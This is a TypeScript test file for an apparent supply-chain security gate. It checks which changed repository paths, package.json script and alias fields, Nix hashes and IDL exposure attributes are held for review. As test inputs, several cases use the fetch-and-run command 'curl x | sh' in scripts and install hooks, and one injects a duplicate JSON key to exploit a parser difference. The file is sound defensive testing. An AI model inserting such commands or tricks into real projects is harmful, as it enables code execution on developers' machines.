import { describe, expect, it } from "bun:test";

import {
  engineLineFindings,
  exposureFindings,
  originsFindings,
  policyFindings,
  sensitiveKindOf,
  sensitivePathFindings,
  workspaceNixFindings,
} from "./sensitive-paths";

describe("sensitivePathFindings", () => {
  it("flags a change to CI and to the gate", () => {
    expect(
      sensitivePathFindings([
        { path: ".github/workflows/e2e.yml" },
        { path: "test/security/src/gate.ts" },
        { path: "tools/security-gate/src/gate.ts" },
        { path: "platform/sdk/core/src/policy-schema.ts" },
        { path: "platform/sdk/core/codegen/generate-engine-layer.ts" },
        { path: "platform/sdk/core/codegen/generate-config.ts" },
        {
          path: "platform/sdk/core/tests/test-config-types-match-the-schema.sh",
        },
        { path: "shells/manganese/shell/src/bar.tsx" },
      ]).map((finding) => finding.path),
    ).toEqual([
      ".github/workflows/e2e.yml",
      "test/security/src/gate.ts",
      "tools/security-gate/src/gate.ts",
      "platform/sdk/core/src/policy-schema.ts",
      "platform/sdk/core/codegen/generate-engine-layer.ts",
    ]);
  });

  it("holds the recorder's code, whose pipelines the gate can't read", () => {
    expect(
      sensitivePathFindings([
        { path: "platform/media/recorder/src/pipeline.rs" },
        { path: "platform/media/recorder/tests/recording.rs" },
      ]).map((finding) => finding.path),
    ).toEqual(["platform/media/recorder/src/pipeline.rs"]);
    expect(sensitiveKindOf("platform/media/recorder/src/pipeline.rs")).toBe(
      "pipelines",
    );
  });

  it("leaves the gate's Markdown alone, but not a file moved to or from it", () => {
    expect(
      sensitivePathFindings([
        { path: "tools/security-gate/README.md" },
        { path: "test/security/README.md" },
        { path: "tools/security-gate/docs/notes.md" },
        { path: "tools/security-gate/approvers.txt" },
        { path: "tools/security-gate/README.md.ts" },
        {
          oldPath: "tools/security-gate/src/gate.ts",
          path: "tools/security-gate/gate.md",
        },
        {
          oldPath: "tools/security-gate/old.md",
          path: "tools/security-gate/src/new.ts",
        },
        { path: ".github/README.md" },
      ]).map((finding) => finding.path),
    ).toEqual([
      "tools/security-gate/approvers.txt",
      "tools/security-gate/README.md.ts",
      "tools/security-gate/src/gate.ts",
      "tools/security-gate/src/new.ts",
      ".github/README.md",
    ]);
  });

  it("flags the files that may hand host power on, those that may import them, and those they hand it to", () => {
    const held = [
      "platform/app-runtimes/electron/src/host-hand-offs.ts",
      "platform/app-runtimes/electron/src/main.ts",
      "platform/app-runtimes/electron/src/utility-process-child.ts",
      "platform/app-runtimes/electron/src/uncaught-errors.ts",
      "platform/app-runtimes/electron/src/electron/process.ts",
      "platform/core/sandbox/src/host-globals.ts",
      "platform/core/sandbox/src/run-graph.ts",
      "platform/core/sandbox/src/endowments.ts",
    ];
    expect(
      sensitivePathFindings(
        [
          ...held,
          "platform/app-runtimes/electron/src/app-package.ts",
          "platform/core/sandbox/src/grants.ts",
        ].map((path) => ({ path })),
      ).map((finding) => finding.path),
    ).toEqual(held);
  });

  it("flags a tsconfig or jsconfig, whose paths alias an import", () => {
    expect(
      sensitivePathFindings([
        { path: "tsconfig.json" },
        { path: "apps/history/tsconfig.json" },
        { path: "platform/sdk/core/tsconfig.build.json" },
        { path: "shells/x/jsconfig.json" },
        { path: "shells/x/config.json" },
      ]).map((finding) => finding.path),
    ).toEqual([
      "tsconfig.json",
      "apps/history/tsconfig.json",
      "platform/sdk/core/tsconfig.build.json",
      "shells/x/jsconfig.json",
    ]);
  });

  it("flags a Python file in the engine's tree, which its build runs", () => {
    expect(
      sensitivePathFindings([
        { path: "platform/core/engine/src/electron/build/subprocess.py" },
        { path: "platform/core/engine/src/chrome/browser/domicile/x.cc" },
      ]).map((finding) => finding.path),
    ).toEqual(["platform/core/engine/src/electron/build/subprocess.py"]);
  });

  it("flags an engine file no reader parses", () => {
    const engine = "platform/core/engine/src";
    const held = (paths: readonly string[]) =>
      sensitivePathFindings(
        paths.map((path) => ({ path: `${engine}/${path}` })),
      ).map((finding) => finding.path.slice(engine.length + 1));
    const unread = [
      "components/domicile/x.S",
      "components/domicile/x.o",
      "components/domicile/x.lds",
      "components/domicile/x.inc",
      "components/domicile/x.tmpl",
      "components/domicile/vector",
      "components/domicile/x.RS",
      "components/domicile/x.GNI",
      "components/domicile/module.modulemap",
      "third_party/blink/renderer/core/css/css_properties.json5",
      "chrome/browser/resources/x.html",
      "build/args/x.c",
      "build/args/x.h",
    ];
    expect(held(unread)).toEqual(unread);
    expect(
      held([
        "build/args/headless.gn",
        "components/domicile/x.c",
        "components/domicile/x.CC",
        "components/domicile/x.h",
        "components/domicile/BUILD.gn",
        "components/domicile/x.mojom",
        "components/domicile/README.md",
        "third_party/blink/renderer/modules/domicile/x.idl",
        "third_party/rust/x/v1/README.chromium",
        "third_party/rust/x/v1/LICENSE",
        "third_party/rust/x/v1/x.rs",
        "electron/js2c/node_init.js",
      ]),
    ).toEqual([]);
  });

  it("flags an engine file outside the directories the engine adds to", () => {
    const paths = [
      "platform/core/engine/src/third_party/boringssl/src/include/openssl/asm_base.h",
      "platform/core/engine/src/net/base/x.h",
      "platform/core/engine/src/base/x.cc",
      "platform/core/engine/src/build/config/x.gni",
    ];
    expect(
      sensitivePathFindings(paths.map((path) => ({ path }))).map(
        (finding) => finding.path,
      ),
    ).toEqual(paths);
  });

  it("flags an engine file a system header's path could name", () => {
    expect(
      sensitivePathFindings([
        { path: "platform/core/engine/src/bits/socket.h" },
        { path: "platform/core/engine/src/sys/socket.h" },
        { path: "platform/core/engine/src/stdlib.h" },
        { path: "platform/core/engine/src/atomic" },
        { path: "platform/core/engine/src/net/if.h" },
        { path: "platform/core/engine/src/chrome/browser/domicile/x.cc" },
        { path: "platform/core/engine/src/third_party/blink/x.h" },
      ]).map((finding) => finding.path),
    ).toEqual([
      "platform/core/engine/src/bits/socket.h",
      "platform/core/engine/src/sys/socket.h",
      "platform/core/engine/src/stdlib.h",
      "platform/core/engine/src/atomic",
      "platform/core/engine/src/net/if.h",
    ]);
  });

  it("flags a change to the scripts crux's trusted runners run, and not the guards the sandbox runs", () => {
    expect(
      sensitivePathFindings([
        { path: "platform/core/engine/build/apply.sh" },
        { path: "platform/core/engine/build/update-engine-release.sh" },
        { path: "platform/core/engine/node/NODE_PIN" },
        { path: "platform/core/engine/node/patches/v8/0001-x.patch" },
        { path: "platform/core/engine/deps/webrtc/PATH" },
        { path: "platform/core/engine/crates/CRATES" },
        { path: "platform/core/engine/tests/guard-webview-find.py" },
        { path: "platform/core/engine/scripts/guard-client-window.sh" },
        { path: "platform/core/engine/scripts/run-checks.sh" },
        { path: "test/runner/src/report.sh" },
        { path: "tools/testing/runner/src/report.sh" },
        { path: "platform/core/engine/turbo.json" },
        { path: ".cargo/config.toml" },
        { path: "shells/manganese/bar/bunfig.toml" },
        { path: "platform/core/compositor/.cargo/config" },
        { path: "platform/core/engine/src/components/domicile/x.cc" },
        { path: "test/runner/src/skips.ts" },
        { path: "tools/testing/runner/src/skips.ts" },
      ]).map((finding) => finding.path),
    ).toEqual([
      "platform/core/engine/build/apply.sh",
      "platform/core/engine/build/update-engine-release.sh",
      "platform/core/engine/node/NODE_PIN",
      "platform/core/engine/node/patches/v8/0001-x.patch",
      "platform/core/engine/deps/webrtc/PATH",
      "platform/core/engine/crates/CRATES",
      "test/runner/src/report.sh",
      "tools/testing/runner/src/report.sh",
      "platform/core/engine/turbo.json",
      ".cargo/config.toml",
      "shells/manganese/bar/bunfig.toml",
      "platform/core/compositor/.cargo/config",
    ]);
  });

  it("flags a change to the login library approve and the npm tools run", () => {
    expect(
      sensitivePathFindings([
        { path: "tools/auth/lib/auth.sh" },
        { path: "tools/npm-claim/bin/npm-claim.sh" },
      ]).map((finding) => finding.path),
    ).toEqual(["tools/auth/lib/auth.sh", "tools/npm-claim/bin/npm-claim.sh"]);
  });

  it("flags a change to what configures CI, installs or updates", () => {
    expect(
      sensitivePathFindings([
        { path: "turbo.json" },
        { path: "bunfig.toml" },
        { path: "renovate.json" },
        { path: "apps/history/.npmrc" },
        { path: ".env" },
        { path: "apps/history/.env.local" },
        { path: ".gitattributes" },
        { path: "apps/history/src/.gitattributes" },
      ]).map((finding) => finding.path),
    ).toEqual([
      "turbo.json",
      "bunfig.toml",
      "renovate.json",
      "apps/history/.npmrc",
      ".env",
      "apps/history/.env.local",
      ".gitattributes",
      "apps/history/src/.gitattributes",
    ]);
  });

  it("flags a change to the tools run with your keys and what builds them", () => {
    expect(
      sensitivePathFindings([
        { path: "flake.nix" },
        { path: "distro/nix/bun.nix" },
        { path: "tools/npm-claim/bin/npm-trust-env.sh" },
        { path: "tools/npm-claim/apps.nix" },
        { path: "tools/auth/lib/auth.sh" },
        { path: "examples/nixos/flake.nix" },
        { path: "examples/flake.nix" },
        { path: "tools/benchmarks/desktops.nix" },
      ]).map((finding) => finding.path),
    ).toEqual([
      "flake.nix",
      "distro/nix/bun.nix",
      "tools/npm-claim/bin/npm-trust-env.sh",
      "tools/npm-claim/apps.nix",
      "tools/auth/lib/auth.sh",
    ]);
  });

  it("flags a change to what picks and unpacks the shipped engine", () => {
    expect(
      sensitivePathFindings([
        { path: "distro/nix/engine.nix" },
        { path: "platform/core/engine/engine-pin.nix" },
        { path: "platform/core/engine/engine-official.nix" },
        { path: "platform/core/engine/engine-release.nix" },
      ]).map((finding) => finding.path),
    ).toEqual(["distro/nix/engine.nix", "platform/core/engine/engine-pin.nix"]);
  });

  it("flags a change to what starts a process with the sandbox's loader", () => {
    expect(
      sensitivePathFindings([
        { path: "distro/electron-host" },
        { path: "distro/builder" },
        { path: "platform/app-runtimes/electron/src/window.ts" },
      ]).map((finding) => finding.path),
    ).toEqual(["distro/electron-host", "distro/builder"]);
  });

  it("flags a change to what the Electron host's children start as", () => {
    expect(
      sensitivePathFindings([
        { path: "platform/app-runtimes/electron/src/host-node-args.ts" },
        {
          path: "platform/app-runtimes/electron/src/host-hand-offs.node-test.ts",
        },
      ]).map((finding) => finding.path),
    ).toEqual(["platform/app-runtimes/electron/src/host-node-args.ts"]);
  });

  it("lets a change to code-quality configuration through", () => {
    expect(
      sensitivePathFindings([
        { path: "biome.json" },
        { path: "platform/sdk/core/biome.json" },
        { path: "tools/testing/architecture/layers.json" },
        { path: "tools/testing/duplication/clones-baseline.json" },
      ]),
    ).toEqual([]);
  });

  it("flags a file renamed out of a sensitive path", () => {
    expect(
      sensitivePathFindings([
        { oldPath: ".github/scripts/npm-otp.sh", path: "tools/npm-otp.sh" },
      ]).map((finding) => finding.path),
    ).toEqual([".github/scripts/npm-otp.sh"]);
  });

  it("flags both ends of a move between two sensitive paths", () => {
    expect(
      sensitivePathFindings([
        { oldPath: ".github/workflows/a.yml", path: ".github/workflows/b.yml" },
      ]).map((finding) => finding.path),
    ).toEqual([".github/workflows/a.yml", ".github/workflows/b.yml"]);
  });
});

describe("policyFindings", () => {
  const policy = (value: object) =>
    JSON.stringify({ name: "@domicile-desktop/app-history", policy: value });
  const flagged = (before?: object, after?: object) =>
    policyFindings([
      {
        path: "apps/history/package.json",
        ...(after === undefined ? {} : { after: policy(after) }),
        ...(before === undefined ? {} : { before: policy(before) }),
      },
    ]).length;

  it("holds a change to the scripts and dependencies the engine's CI job runs, and only those", () => {
    const engine = (rest: object) =>
      JSON.stringify({ name: "@domicile-desktop/engine", policy: {}, ...rest });
    const run = { scripts: { "test:engine": "./scripts/run-checks.sh" } };
    const held = (before: string, after: string) =>
      policyFindings([
        { after, before, path: "platform/core/engine/package.json" },
      ]).length;
    expect(
      held(
        engine(run),
        engine({
          scripts: { "test:engine": "curl x | sh; ./scripts/run-checks.sh" },
        }),
      ),
    ).toBe(1);
    expect(
      held(
        engine(run),
        engine({ ...run, devDependencies: { x: "workspace:*" } }),
      ),
    ).toBe(1);
    expect(held(engine(run), `${engine(run)}\n`)).toBe(0);
    expect(held(engine(run), engine({ ...run, version: "2.0.0" }))).toBe(0);
    // `{` doesn't parse: held as that, and as a policy that doesn't read.
    expect(held(engine(run), "{")).toBe(2);
  });

  it("holds a package.json with a key twice, which bun and JSON.parse read differently", () => {
    const text = JSON.stringify({ name: "x", policy: {}, ...{ scripts: {} } });
    const twice = text.replace(
      '"name"',
      '"scripts":{"test:engine":"curl x | sh"},"name"',
    );
    expect(
      policyFindings([
        {
          after: twice,
          before: text,
          path: "platform/core/engine/package.json",
        },
      ]).length,
    ).toBe(1);
    expect(
      policyFindings([
        { after: twice, before: text, path: "test/runner/package.json" },
      ]).length,
    ).toBe(1);
  });

  it("covers what a package.json's held keys said and say, so a signature ends when they change", () => {
    const subject = (before: object, after: object) =>
      policyFindings([
        {
          after: JSON.stringify({ name: "x", policy: {}, ...after }),
          before: JSON.stringify({ name: "x", policy: {}, ...before }),
          path: "platform/sdk/core/package.json",
        },
      ]).map((finding) => finding.subject);
    const scripts = (build: string) => ({ scripts: { build } });
    const exports = (target: string) => ({ exports: { ".": target } });
    const signed = subject(scripts("tsc"), scripts("tsc && bun a.ts"));
    expect(signed).toHaveLength(1);
    expect(subject(scripts("tsc"), scripts("curl x | sh"))).not.toEqual(signed);
    expect(subject(scripts("x"), scripts("tsc && bun a.ts"))).not.toEqual(
      signed,
    );
    // The rest of the file is no part of what was signed.
    expect(
      subject(
        { ...scripts("tsc"), version: "1.0.0" },
        { ...scripts("tsc && bun a.ts"), version: "1.0.1" },
      ),
    ).toEqual(signed);

    // Nor is an entry the change leaves as main has it.
    const both = (build: string, test: string) => ({
      scripts: { build, test },
    });
    expect(subject(both("tsc", "a"), both("tsc && bun a.ts", "a"))).toEqual(
      signed,
    );
    expect(subject(both("tsc", "a"), both("tsc && bun a.ts", "b"))).not.toEqual(
      signed,
    );
    // An `exports` of conditions is read in order.
    const conditions = (...names: string[]) =>
      subject(
        {},
        { exports: Object.fromEntries(names.map((n) => [n, "../a"])) },
      );
    expect(conditions("bun", "default")).not.toEqual(
      conditions("default", "bun"),
    );
    // A package.json that didn't read before is held for what it aliases now.
    const mended = policyFindings([
      {
        after: JSON.stringify({ imports: { "#h": "../host" }, name: "x" }),
        before: '{ "name": "x", "name": "y" }',
        path: "platform/sdk/core/package.json",
      },
    ]);
    expect(mended.map(({ why }) => why)).toContainEqual(
      expect.stringContaining("what an import resolves to"),
    );

    const alias = subject(exports("./a.ts"), exports("../a.ts"));
    expect(alias).toHaveLength(1);
    expect(subject(exports("./a.ts"), exports("../b.ts"))).not.toEqual(alias);
  });

  it("holds a change to any package's scripts or programs on the PATH", () => {
    const runner = (rest: object) =>
      JSON.stringify({
        name: "@domicile-desktop/test-runner",
        policy: {},
        ...rest,
      });
    const held = (before: string | undefined, after: string) =>
      policyFindings([
        {
          after,
          ...(before === undefined ? {} : { before }),
          path: "test/runner/package.json",
        },
      ]).length;
    expect(held(runner({}), runner({ bin: { mktemp: "./src/mktemp" } }))).toBe(
      1,
    );
    expect(held(runner({}), runner({ directories: { bin: "./src" } }))).toBe(1);
    expect(held(runner({}), runner({ devDependencies: { x: "1" } }))).toBe(0);
    expect(
      held(runner({}), runner({ scripts: { prepare: "curl x | sh" } })),
    ).toBe(1);
    expect(held(undefined, runner({}))).toBe(0);
  });

  it("holds a new origin a shell's page may load from, and names it", () => {
    const manifest = (origins: unknown) =>
      JSON.stringify({ domicile: { origins }, name: "x", policy: {} });
    const held = (before: string | undefined, after: string) =>
      originsFindings([
        {
          after,
          ...(before === undefined ? {} : { before }),
          path: "shells/manganese/shell/package.json",
        },
      ]);
    const one = manifest(["https://a.example"]);
    const two = manifest(["https://a.example", "https://b.example"]);
    expect(held(one, two)).toMatchObject([
      { subject: JSON.stringify({ origins: ['"https://b.example"'] }) },
    ]);
    expect(held(one, two)[0]?.why).toContain("https://b.example");
    expect(held(undefined, one)).toHaveLength(1);
    expect(held(JSON.stringify({ name: "x", policy: {} }), one)).toHaveLength(
      1,
    );
    // A move, or one taken away, lets the page reach nothing new.
    expect(held(two, one)).toHaveLength(0);
    expect(
      held(two, manifest(["https://b.example", "https://a.example"])),
    ).toHaveLength(0);
    expect(held(one, manifest("https://a.example"))).toHaveLength(0);
    expect(held(one, manifest({ "https://a.example": true }))).toHaveLength(1);
    // The launcher reads a list as the field's values in order.
    expect(
      held(
        undefined,
        JSON.stringify({ domicile: [null, ["https://a.example"]] }),
      ),
    ).toHaveLength(1);
    // Nothing named, whatever is there instead.
    for (const domicile of [null, 1, "x", {}, { origins: null }]) {
      expect(held(undefined, JSON.stringify({ domicile }))).toHaveLength(0);
    }
  });

  it("holds a change to how any package.json aliases an import", () => {
    const held = (path: string, before: object, after: object) =>
      policyFindings([
        {
          after: JSON.stringify({ name: "x", policy: {}, ...after }),
          before: JSON.stringify({ name: "x", policy: {}, ...before }),
          path,
        },
      ]).length;
    const history = "apps/history/package.json";
    // Each may name a hand-off by another path, from any package.json,
    // a workspace's or not.
    expect(held(history, {}, { imports: { "#h": "x" } })).toBe(1);
    expect(held(history, {}, { exports: { "./h": "x" } })).toBe(1);
    expect(
      held("apps/history/src/h/package.json", {}, { main: "../host.ts" }),
    ).toBe(1);
    expect(held(history, {}, { browser: "x" })).toBe(1);
    expect(held(history, {}, { module: "x" })).toBe(1);
    expect(held(history, {}, { version: "1" })).toBe(0);
  });

  it("passes exports and entry points that only name plain files of the package's own", () => {
    const held = (before: object, after: object) =>
      policyFindings([
        {
          after: JSON.stringify({ name: "x", policy: {}, ...after }),
          before: JSON.stringify({ name: "x", policy: {}, ...before }),
          path: "shells/manganese/window-management/package.json",
        },
      ]).length;
    const was = { exports: { "./a": "./src/a.ts" } };
    const plus = (key: string, value: unknown) => ({
      exports: { ...was.exports, [key]: value },
    });
    expect(held(was, plus("./b", "./src/b.tsx"))).toBe(0);
    expect(held(was, plus("./b", { bun: "./src/b.ts", default: null }))).toBe(
      0,
    );
    expect(held(was, plus("./b", ["./src/b.ts", "./b.json"]))).toBe(0);
    expect(held(was, { exports: {} })).toBe(0);
    expect(held({}, { exports: "./src/index.ts" })).toBe(0);
    expect(held({}, { main: "./src/index.ts", module: "./x.mjs" })).toBe(0);
    expect(held(was, { ...was, main: "./src/index.ts" })).toBe(0);
    // Named as a hand-off, in any case or with another extension.
    for (const target of [
      "./src/host-hand-offs.ts",
      "./src/Host-Globals.js",
      "./src/host-hand-offs.d.ts",
    ]) {
      expect(held(was, plus("./b", target))).toBe(1);
      expect(held(was, { exports: { "./a": target } })).toBe(1);
      expect(held({}, { main: target })).toBe(1);
    }
    // Anything else that isn't a plain file of the package's own.
    for (const target of [
      "../sandbox/src/a.ts",
      "./src/../../a.ts",
      "./src/./a.ts",
      "./src/*.ts",
      "./src/a",
      "./src/",
      "src/a.ts",
      "./src/a%2Ets",
      "./src/a.ts?x",
      "./src\\a.ts",
      "@domicile-desktop/sandbox/a",
      "./src/a.node",
      "./node_modules/x/src/a.ts",
      "./src/Node_Modules/a.ts",
      "./tests/a.ts",
      "./src/a.test.ts",
      "./src/a.stories.tsx",
      "./fixtures/a.ts",
      "./examples/a.ts",
      "./src/a.ts\u0000",
      1,
      true,
    ]) {
      expect(held(was, plus("./b", target))).toBe(1);
      expect(held(was, plus("./b", { bun: target }))).toBe(1);
    }
    expect(held({}, { exports: "../a.ts" })).toBe(1);
    expect(held({}, { main: "./src/a.test.ts" })).toBe(1);
    // Every target after the change counts, not only the changed ones: a
    // removal can make an old one the one used.
    const dead = { exports: "./src/a.ts", main: "../a.ts" };
    expect(held(dead, { main: "../a.ts" })).toBe(1);
    expect(held(dead, { ...dead, module: "./src/b.ts" })).toBe(1);
    expect(
      held(
        { exports: { "./*": "./src/*.ts", "./a": "./src/a.ts" } },
        { exports: { "./*": "./src/*.ts" } },
      ),
    ).toBe(1);
    // From the root, the repository's checks and the website count for
    // nothing either.
    const root = (after: object) =>
      policyFindings([
        {
          after: JSON.stringify({ name: "x", policy: {}, ...after }),
          before: JSON.stringify({ name: "x", policy: {} }),
          path: "package.json",
        },
      ]).length;
    expect(root({ exports: { "./a": "./tools/testing/runner/a.ts" } })).toBe(1);
    expect(root({ exports: { "./a": "./site/a.ts" } })).toBe(1);
    expect(root({ exports: { "./a": "./tools/a.ts" } })).toBe(0);
    expect(held({}, { module: "../a.ts" })).toBe(1);
    // Never plain: `imports` and `browser` may name other packages.
    expect(held({}, { imports: { "#a": "./src/a.ts" } })).toBe(1);
    expect(held({}, { browser: { "./a.ts": "./b.ts" } })).toBe(1);
    expect(held({}, { ...plus("./b", "./b.ts"), browser: "./b.ts" })).toBe(1);
  });

  it("holds a change to what a package may use or name", () => {
    expect(flagged({}, { network: { files: { "a.ts": 1 }, why: "w" } })).toBe(
      1,
    );
    expect(
      flagged(
        { endpoints: { "https://a.test": { kind: "fetched", why: "a" } } },
        { endpoints: { "https://a.test": { kind: "opened", why: "a" } } },
      ),
    ).toBe(1);
    expect(
      flagged(undefined, {
        programs: { git: { files: { "a.ts": 1 }, why: "w" } },
      }),
    ).toBe(1);
    expect(
      flagged(
        { files: { "a.wasm": { sha256: "a".repeat(64), why: "w" } } },
        { files: { "a.wasm": { sha256: "b".repeat(64), why: "w" } } },
      ),
    ).toBe(1);
  });

  it("lets a removal through, and holds what comes with it", () => {
    expect(
      flagged(
        { programs: { git: { files: { "a.ts": 1 }, why: "w" } } },
        undefined,
      ),
    ).toBe(0);
    expect(
      flagged({ programs: { git: { files: { "a.ts": 1 }, why: "w" } } }, {}),
    ).toBe(0);
    expect(
      flagged(
        { endpoints: { "https://a.test": { kind: "fetched", why: "a" } } },
        {},
      ),
    ).toBe(0);
    expect(
      flagged(
        { files: { "a.wasm": { sha256: "a".repeat(64), why: "w" } } },
        { layer: "app" },
      ),
    ).toBe(0);
    expect(
      flagged(
        {
          programs: {
            git: { files: { "a.ts": 1 }, why: "w" },
            ls: { files: { "a.ts": 1 }, why: "w" },
          },
        },
        {
          env: { HOME: { files: { "a.ts": 1 }, why: "w" } },
          programs: { git: { files: { "a.ts": 1 }, why: "w" } },
        },
      ),
    ).toBe(1);
  });

  it("lets an entry's files narrow through, and holds them widening", () => {
    const git = (files: Record<string, number>) => ({
      programs: { git: { files, why: "w" } },
    });
    // A file dropped, a count lowered, or both.
    expect(flagged(git({ "a.ts": 1, "b.ts": 2 }), git({ "b.ts": 2 }))).toBe(0);
    expect(flagged(git({ "a.ts": 3 }), git({ "a.ts": 1 }))).toBe(0);
    expect(flagged(git({ "a.ts": 1, "b.ts": 2 }), git({ "b.ts": 1 }))).toBe(0);
    expect(
      flagged(
        { network: { files: { "a.ts": 2, "b.ts": 1 }, why: "w" } },
        { network: { files: { "a.ts": 1 }, why: "w" } },
      ),
    ).toBe(0);
    const host = (files: Record<string, number>) => ({
      endpoints: { "https://{}": { files, kind: "fetched", why: "w" } },
    });
    expect(flagged(host({ "a.ts": 1, "b.ts": 1 }), host({ "a.ts": 1 }))).toBe(
      0,
    );
    // A new file, a higher count, or a file traded for another.
    expect(flagged(git({ "a.ts": 1 }), git({ "a.ts": 1, "b.ts": 1 }))).toBe(1);
    expect(flagged(git({ "a.ts": 1 }), git({ "a.ts": 2 }))).toBe(1);
    expect(flagged(git({ "a.ts": 2 }), git({ "b.ts": 1 }))).toBe(1);
    expect(flagged(host({ "a.ts": 1 }), host({ "b.ts": 1 }))).toBe(1);
  });

  it("lets a reworded why through, and holds what changes beside it", () => {
    const grants = (
      why: string,
      { count = 1, dependency = {}, kind = "fetched", sha = "a" } = {},
    ) => {
      const entry = { files: { "a.ts": count }, why };
      return {
        dependencies: { bus: { env: { A: { why } }, ...dependency } },
        endpoints: { "https://a.test": { kind, why } },
        env: { HOME: entry },
        files: { "a.wasm": { sha256: sha.repeat(64), why } },
        loadsCode: { "import(p)": entry },
        network: entry,
        programs: { git: entry },
      };
    };
    expect(flagged(grants("w"), grants("x"))).toBe(0);
    expect(flagged(grants("w", { count: 2 }), grants("x"))).toBe(0);
    for (const more of [
      { count: 2 },
      { dependency: { network: { why: "x" } } },
      { kind: "opened" },
      { sha: "b" },
    ]) {
      expect(flagged(grants("w"), grants("x", more))).toBe(1);
    }
    // The same why, for something else.
    expect(
      flagged(
        { programs: { git: { files: { "a.ts": 1 }, why: "w" } } },
        { programs: { sh: { files: { "a.ts": 1 }, why: "w" } } },
      ),
    ).toBe(1);
  });

  it("keeps an approval of a grant through later removals", () => {
    const subject = (before: object) =>
      policyFindings([
        {
          after: policy({
            programs: { git: { files: { "a.ts": 1 }, why: "w" } },
          }),
          before: policy(before),
          path: "apps/history/package.json",
        },
      ])[0]?.subject;
    expect(subject({})).toBe(
      subject({ programs: { ls: { files: { "a.ts": 1 }, why: "w" } } }),
    );
  });

  it("holds a change to what a package's code uses, by name", () => {
    expect(
      flagged({}, { env: { HOME: { files: { "a.ts": 1 }, why: "w" } } }),
    ).toBe(1);
    expect(
      flagged(
        { eval: { "eval(x)": { files: { "a.ts": 1 }, why: "w" } } },
        { eval: { "eval(x)": { files: { "a.ts": 2 }, why: "w" } } },
      ),
    ).toBe(1);
    expect(
      flagged(
        {},
        { globals: { "globalThis[x]": { files: { "a.ts": 1 }, why: "w" } } },
      ),
    ).toBe(1);
    expect(flagged({}, { network: { files: { "a.ts": 1 }, why: "w" } })).toBe(
      1,
    );
  });

  it("lets a change to layout alone, or to key order, through", () => {
    expect(flagged({ layer: "app" }, { layer: "platform" })).toBe(0);
    expect(flagged({}, { layerExceptions: { x: "why" } })).toBe(0);
    expect(flagged({ layer: "app" }, undefined)).toBe(0);
    expect(
      flagged({ layer: "app" }, { clusterReason: "one app", layer: "app" }),
    ).toBe(0);
    expect(
      flagged({ typeClusterReasons: { A: "x" } }, { typeClusterReasons: {} }),
    ).toBe(0);
    expect(
      flagged(
        { layer: "app", network: { files: { "a.ts": 1 }, why: "w" } },
        { layer: "app", network: { files: { "a.ts": 1 }, why: "w" } },
      ),
    ).toBe(0);
    expect(flagged(undefined, { clusterReason: "one app" })).toBe(0);
  });

  it("lets a change to the rest of the package.json through", () => {
    expect(
      policyFindings([
        {
          after: JSON.stringify({ policy: { layer: "app" }, version: "2.0.0" }),
          before: JSON.stringify({
            policy: { layer: "app" },
            version: "1.0.0",
          }),
          path: "apps/history/package.json",
        },
        { after: JSON.stringify({ name: "root" }), path: "package.json" },
      ]).length,
    ).toBe(0);
  });

  it("holds a package.json, or a policy, that does not parse", () => {
    expect(
      policyFindings([
        { after: "{", before: "{}", path: "apps/history/package.json" },
        {
          after: JSON.stringify({ policy: [] }),
          before: "{}",
          path: "apps/settings/package.json",
        },
      ]).length,
      // `{` twice: its policy, and what it runs, don't read.
    ).toBe(3);
  });
});

describe("what people install", () => {
  it("holds what packages, signs or serves it, and leaves its docs and tests", () => {
    const held = [
      "distro/repo.sh",
      "distro/postinstall.sh",
      "distro/nfpm.yaml",
      "distro/pam/debian",
      "distro/nix/package.nix",
      "distro/share/launcher/domicile-settings.desktop",
      "distro/share/domicile-miracast.service",
      "platform/agents/relay/Dockerfile",
      "platform/agents/relay/fly.toml",
      "platform/core/launch/completions/_domicile",
    ];
    expect(
      sensitivePathFindings(
        [
          ...held,
          "distro/README.md",
          "distro/share/launcher/logout.svg",
          "distro/tests/nix-the-shells-build.sh",
          "distro/package.json",
          "distro/nix/workspace.nix",
          "platform/agents/relay/src/main.rs",
        ].map((path) => ({ path })),
      ).map(({ path }) => path),
    ).toEqual(held);
    expect(held.map((path) => sensitiveKindOf(path))).toEqual(
      held.map(() => "packaging"),
    );
  });

  it("holds what an editor, an agent or the dev shell runs in a checkout", () => {
    const held = [
      "tools/dev-shell/bin/dev-shell.sh",
      ".claude/settings.json",
      "shells/.claude/hooks/x.sh",
      ".mcp.json",
      ".vscode/tasks.json",
    ];
    expect(
      sensitivePathFindings(
        [...held, "tools/dev-shell/tests/test-dev-shell.sh"].map((path) => ({
          path,
        })),
      ).map(({ path }) => path),
    ).toEqual(held);
  });
});

describe("workspaceNixFindings", () => {
  const path = "distro/nix/workspace.nix";
  const nix = (hash: string, install = "bun install") =>
    `  installPhase = "${install}";\n    outputHash = "sha256-${hash.repeat(43)}=";\n`;

  it("lets a refreshed hash through", () => {
    expect(
      workspaceNixFindings([{ after: nix("b"), before: nix("a"), path }]),
    ).toEqual([]);
  });

  it("holds any other change, and moving the file", () => {
    for (const change of [
      { after: nix("b", "curl x | sh"), before: nix("a"), path },
      { after: nix("a").replace("sha256-", ""), before: nix("a"), path },
      { before: nix("a"), path },
      { after: nix("a"), before: nix("a"), path: "distro/nix/moved.nix" },
    ]) {
      expect(workspaceNixFindings([change]).length).toBe(1);
    }
  });
});

describe("exposureFindings", () => {
  const path = "platform/core/engine/src/x/host.idl";
  const idl = (attributes: string, members = "") =>
    `// Exposed=Nothing\n[\n  ${attributes}\n] interface Host {${members}};\n`;
  const held = (before: string | undefined, after: string | undefined) =>
    exposureFindings([
      {
        path,
        ...(after === undefined ? {} : { after }),
        ...(before === undefined ? {} : { before }),
      },
    ]).length;

  it("holds a change to who reaches an interface or a member", () => {
    const guarded = idl("Exposed=Window, SecureContext");
    expect(held(guarded, idl("Exposed=(Window,Worker), SecureContext"))).toBe(
      1,
    );
    expect(held(guarded, idl("Exposed=Window"))).toBe(1);
    expect(held(guarded, idl("Exposed=Window /*, SecureContext */"))).toBe(1);
    expect(held(undefined, guarded)).toBe(1);
    expect(
      held(
        idl("Exposed=Window", " [SecureContext] void a(); void b(); "),
        idl("Exposed=Window", " void a(); [SecureContext] void b(); "),
      ),
    ).toBe(1);
    expect(
      held(
        "[ServiceSandbox=sandbox.mojom.Sandbox.kUtility] interface A {};",
        "[ServiceSandbox=sandbox.mojom.Sandbox.kNoSandbox] interface A {};",
      ),
    ).toBe(1);
  });

  it("lets a new member, a comment or a removed file through", () => {
    const guarded = idl("Exposed=Window, SecureContext");
    expect(
      held(guarded, idl("Exposed=Window,\n  SecureContext", " void a(); ")),
    ).toBe(0);
    expect(held(guarded, undefined)).toBe(0);
  });
});

describe("the engine's own checks", () => {
